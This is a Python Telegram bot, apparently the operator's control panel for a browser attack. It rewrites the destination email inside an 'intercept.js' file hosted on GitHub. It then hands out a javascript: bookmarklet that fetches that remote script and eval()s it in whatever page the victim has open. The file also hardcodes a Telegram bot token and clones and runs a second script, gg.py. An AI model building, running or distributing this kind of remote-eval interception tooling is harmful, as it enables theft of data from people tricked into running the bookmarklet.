import subprocess
import sys
import importlib
import os
import re
import base64
import json
import shutil

# ===== AUTO INSTALL DEPENDENCIES =====
REQUIRED_PACKAGES = {
    "requests": "requests",
    "telegram": "python-telegram-bot",
}

def install_missing_packages():
    for module_name, pip_name in REQUIRED_PACKAGES.items():
        try:
            importlib.import_module(module_name)
        except ImportError:
            print(f"⏳ {pip_name} ماكانش مثبت، جاري التثبيت...")
            try:
                subprocess.check_call(
                    [sys.executable, "-m", "pip", "install", "--upgrade", pip_name],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.STDOUT,
                )
                print(f"✅ {pip_name} تثبت بنجاح")
                importlib.invalidate_caches()
                importlib.import_module(module_name)
            except subprocess.CalledProcessError as e:
                print(f"❌ فشل تثبيت {pip_name}: {e}")
                sys.exit(1)

install_missing_packages()

# ===== IMPORTS (من بعد التثبيت) =====
import requests
from telegram import Update
from telegram.ext import (
    Application, CommandHandler,
    MessageHandler, ContextTypes, filters
)

# ===== CONFIGURATION =====
# ⚠️ بدل هاد البوت توكن بواحد جديد من BotFather!
BOT_TOKEN = "8535205287:AAGT-kBBD5bcWZuIofchg2KcEEM8_fG6y6w"
GITHUB_USERNAME = "anashamza159"
ADMIN_ID = 8135760174

REPO = "script-mystake"
BRANCH = "main"
FILE_PATH = "intercept.js"
REPO_URL = f"https://github.com/{GITHUB_USERNAME}/{REPO}.git"

API = f"https://api.github.com/repos/{GITHUB_USERNAME}/{REPO}/contents/{FILE_PATH}"
CONFIG_FILE = "config.json"
CLONE_DIR = "script-mystake"

waiting = set()

# ===== TOKEN MANAGEMENT =====
def load_token():
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, "r") as f:
                return json.load(f).get("github_token")
        except Exception:
            return None
    return None

def save_token(token):
    with open(CONFIG_FILE, "w") as f:
        json.dump({"github_token": token}, f)

GITHUB_TOKEN = load_token()

def github_headers():
    return {
        "Authorization": f"Bearer {GITHUB_TOKEN}",
        "Accept": "application/vnd.github+json"
    }

def escape_md(text):
    escape_chars = r'_*[]()~`>#+-=|{}.!\\'
    return ''.join(f'\\{char}' if char in escape_chars else char for char in text)

# ===== GIT FUNCTIONS =====
def clone_and_run():
    """دالة كتمسح النسخة القديمة، كتحمل جديدة، وكتشغل gg.py"""
    try:
        # 1. مسح النسخة القديمة يلا كانت
        if os.path.exists(CLONE_DIR):
            shutil.rmtree(CLONE_DIR)
            print(f"🗑️ تم مسح المجلد القديم: {CLONE_DIR}")

        # 2. تحميل النسخة الجديدة
        print(f"📥 جاري تحميل: {REPO_URL}")
        subprocess.check_call(["git", "clone", REPO_URL], stdout=subprocess.DEVNULL, stderr=subprocess.STDOUT)

        # 3. الدخول لـ المجلد وتشغيل gg.py
        bot_script = os.path.join(CLONE_DIR, "gg.py")
        if not os.path.exists(bot_script):
            print(f"❌ ما لقيتش الملف: {bot_script}")
            return False

        print(f"🚀 جاري تشغيل: {bot_script}")
        os.chdir(CLONE_DIR)
        subprocess.check_call([sys.executable, "gg.py"])
        
        # الرجوع للمسار الأصلي
        os.chdir("..")
        return True

    except Exception as e:
        print(f"❌ وقع خطأ: {e}")
        return False

# ===== BOT COMMANDS =====

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return
    
    if not GITHUB_TOKEN:
        await update.message.reply_text(
            "⚠️ البوت مازال ما تسجلش التوكن ديال GitHub!\n\n"
            "صيفط هاد الأمر:\n"
            "`/settoken ghp_xxxxxxxxxxxxxxxxxxxx`",
            parse_mode='MarkdownV2'
        )
        return

    await update.message.reply_text(
        "🤖 GitHub Email Editor\n\n"
        "أرسل الإيميل الجديد مباشرة هنا لتغييره في الملف، أو استعمل:\n"
        "/setemail لتغيير الإيميل.\n"
        "/settoken لتغيير توكن GitHub.\n"
        "/update لتحميل النسخة الجديدة وتشغيل gg.py."
    )

async def settoken(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return
    
    if not context.args:
        await update.message.reply_text("📌 استعمل: `/settoken ghp_xxxxxxxxxxxx`", parse_mode='Markdown')
        return
    
    token = context.args[0].strip()
    
    if not token.startswith("ghp_"):
        await update.message.reply_text("❌ التوكن خاصو يبدا بـ `ghp_`", parse_mode='Markdown')
        return
    
    save_token(token)
    global GITHUB_TOKEN
    GITHUB_TOKEN = token
    
    try:
        await update.message.delete()
    except Exception:
        pass
    
    await update.message.reply_text(
        "✅ التوكن تسجل بنجاح!\n"
        "🔒 الرسالة اللي فيها التوكن تمسحات."
    )

async def setemail(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return
    
    if not GITHUB_TOKEN:
        await update.message.reply_text("⚠️ خاصك تسجل التوكن الأول بـ `/settoken ghp_xxxxx`", parse_mode='Markdown')
        return
        
    waiting.add(update.effective_user.id)
    await update.message.reply_text("📧 صيفط الإيميل الجديد:")

async def update_repo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID:
        return
    
    await update.message.reply_text("⏳ جاري تحميل النسخة الجديدة وتشغيل gg.py...")
    
    # كنشغلو الدالة فـ الخلفية باش البوت ما يتوقفش
    import threading
    def run_in_background():
        success = clone_and_run()
        if success:
            print("✅ عملية التحديث كملت بنجاح.")
        else:
            print("❌ عملية التحديث فشلت.")
            
    thread = threading.Thread(target=run_in_background)
    thread.start()
    
    await update.message.reply_text(
        "🚀 عملية التحديث بدات فـ الخلفية!\n"
        "تحقق من الـ Terminal باش تشوف التقدم."
    )

async def handle_email(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != ADMIN_ID or user_id not in waiting:
        return

    email = update.message.text.strip()
    
    if not re.fullmatch(r"[^@\s]+@[^@\s]+\.[^@\s]+", email):
        await update.message.reply_text("❌ الإيميل غير صالح.")
        return

    waiting.discard(user_id)
    await update.message.reply_text("⏳ جاري التعديل فـ GitHub...")

    try:
        response = requests.get(API, headers=github_headers(), timeout=20)
        
        if response.status_code == 401:
            await update.message.reply_text(
                "❌ التوكن ديال GitHub ماشي صالح (401 Unauthorized).\n"
                "صيفط توكن جديد بـ `/settoken ghp_xxxxx`",
                parse_mode='Markdown'
            )
            return
            
        response.raise_for_status()
        data = response.json()

        b64_clean = data["content"].replace("\n", "")
        content = base64.b64decode(b64_clean).decode("utf-8")

        pattern = r'(?:const\s+E\s*=\s*"[^"]+"|atob\("[^"]+"\))'
        
        if not re.search(pattern, content):
            await update.message.reply_text(
                "❌ ما لقيتش متغير الإيميل فـ الملف.\n"
                "تأكد أن فيه `const E=\"...\"` ولا `atob(\"...\")`.",
                parse_mode='Markdown'
            )
            return

        email_b64 = base64.b64encode(email.encode()).decode()
        
        if "atob(" in content:
            new_content = re.sub(pattern, f'atob("{email_b64}")', content, count=1)
        else:
            new_content = re.sub(pattern, f'const E="{email}";', content, count=1)

        if new_content == content:
            await update.message.reply_text("ℹ️ الإيميل هو نفسه الموجود، ماكاين حتى تبديل.")
            return

        payload = {
            "message": f"Update email to {email}",
            "content": base64.b64encode(new_content.encode("utf-8")).decode("ascii"),
            "sha": data["sha"],
            "branch": BRANCH
        }

        result = requests.put(API, headers=github_headers(), json=payload, timeout=20)
        result.raise_for_status()

        bookmarklet_code = f"javascript:fetch('https://raw.githubusercontent.com/{GITHUB_USERNAME}/{REPO}/{BRANCH}/{FILE_PATH}').then(r=>r.text()).then(t=>eval(t))"
        escaped_code = escape_md(bookmarklet_code)

        msg_text = (
            "✅ *تم تبديل الإيميل بنجاح فـ GitHub\\!*\n\n"
            f"📧 *الإيميل الجديد:* `{escape_md(email)}`\n\n"
            "👇 *هاهو الكود ديال الـ Bookmark جاهز، كليكي عليه باش يتنسخ:*\n\n"
            f"```javascript\n{bookmarklet_code}\n```"
        )

        await update.message.reply_text(msg_text, parse_mode='MarkdownV2')

    except requests.exceptions.RequestException as e:
        await update.message.reply_text(f"❌ مشكل فـ GitHub: {str(e)[:200]}")
    except Exception as error:
        await update.message.reply_text(f"❌ وقع خطأ: {str(error)[:300]}")

def main():
    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("settoken", settoken))
    app.add_handler(CommandHandler("setemail", setemail))
    app.add_handler(CommandHandler("update", update_repo))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_email))

    print("🤖 Bot is running...")
    app.run_polling()

if __name__ == "__main__":
    main()
